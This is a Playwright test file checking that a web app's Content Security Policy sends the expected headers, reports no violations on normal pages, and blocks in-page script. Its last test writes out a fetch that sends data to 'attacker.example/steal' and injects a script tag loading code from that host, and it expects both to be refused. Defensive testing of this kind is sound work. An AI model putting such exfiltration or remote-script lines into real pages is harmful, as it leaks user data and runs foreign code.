import { expect, test, type Page } from "@playwright/test";
import { hasSupabase, loginBrowser, newGuest } from "./support/accounts";

// The Content Security Policy (src/lib/csp.ts): Scrim's own pages load with
// no violations, and a script on the page can't send data anywhere else.

/**
 * Waits for a page to load and settle. Not "networkidle": Turnstile on the
 * guest form keeps talking to Cloudflare, so the network never goes quiet.
 */
async function settle(page: Page) {
  await page.waitForLoadState("load");
  // Violations come in as the page's scripts run; give them a moment.
  await page.waitForTimeout(2000);
}

/** Collects CSP violations reported on the page from now on. */
async function watchViolations(page: Page) {
  await page.addInitScript(() => {
    (window as unknown as { cspViolations: string[] }).cspViolations = [];
    document.addEventListener("securitypolicyviolation", (e) => {
      (window as unknown as { cspViolations: string[] }).cspViolations.push(`${e.violatedDirective} ${e.blockedURI}`);
    });
  });
  return () => page.evaluate(() => (window as unknown as { cspViolations: string[] }).cspViolations);
}

test("pages are served with the policy", async ({ request }) => {
  const res = await request.get("/");
  const csp = res.headers()["content-security-policy"];
  expect(csp).toContain("frame-ancestors 'none'");
  expect(csp).toContain("connect-src 'self'");
  expect(csp).toContain("object-src 'none'");
});

test("signed-out pages load without violations", async ({ page }) => {
  const violations = await watchViolations(page);
  for (const path of ["/", "/games", "/privacy"]) {
    await page.goto(path);
    await settle(page);
    expect(await violations(), path).toEqual([]);
  }
});

test("signed-in pages load without violations", async ({ page, context }) => {
  test.skip(!hasSupabase, "Needs NEXT_PUBLIC_SUPABASE_URL and key in .env.local");
  // Guests can't make crews; an unknown invite code still loads the crew view
  // and its Supabase calls.
  const guest = await newGuest("Csp Check");
  await loginBrowser(context, guest);
  const violations = await watchViolations(page);
  for (const path of ["/", "/profile", "/crew/nosuchcrew"]) {
    await page.goto(path);
    await settle(page);
    expect(await violations(), path).toEqual([]);
  }
});

test("a script on the page can't send data to another site", async ({ page }) => {
  const violations = await watchViolations(page);
  await page.goto("/");
  const blocked = await page.evaluate(async () => {
    try {
      await fetch("https://attacker.example/steal?d=1", { mode: "no-cors" });
      return false;
    } catch {
      return true;
    }
  });
  expect(blocked).toBe(true);
  // Loading a script from elsewhere is refused too.
  await page.evaluate(() => {
    const s = document.createElement("script");
    s.src = "https://attacker.example/x.js";
    document.head.appendChild(s);
  });
  await expect
    .poll(violations)
    .toEqual(expect.arrayContaining([expect.stringMatching(/^connect-src https:\/\/attacker\.example/), expect.stringMatching(/^script-src(-elem)? https:\/\/attacker\.example/)]));
});
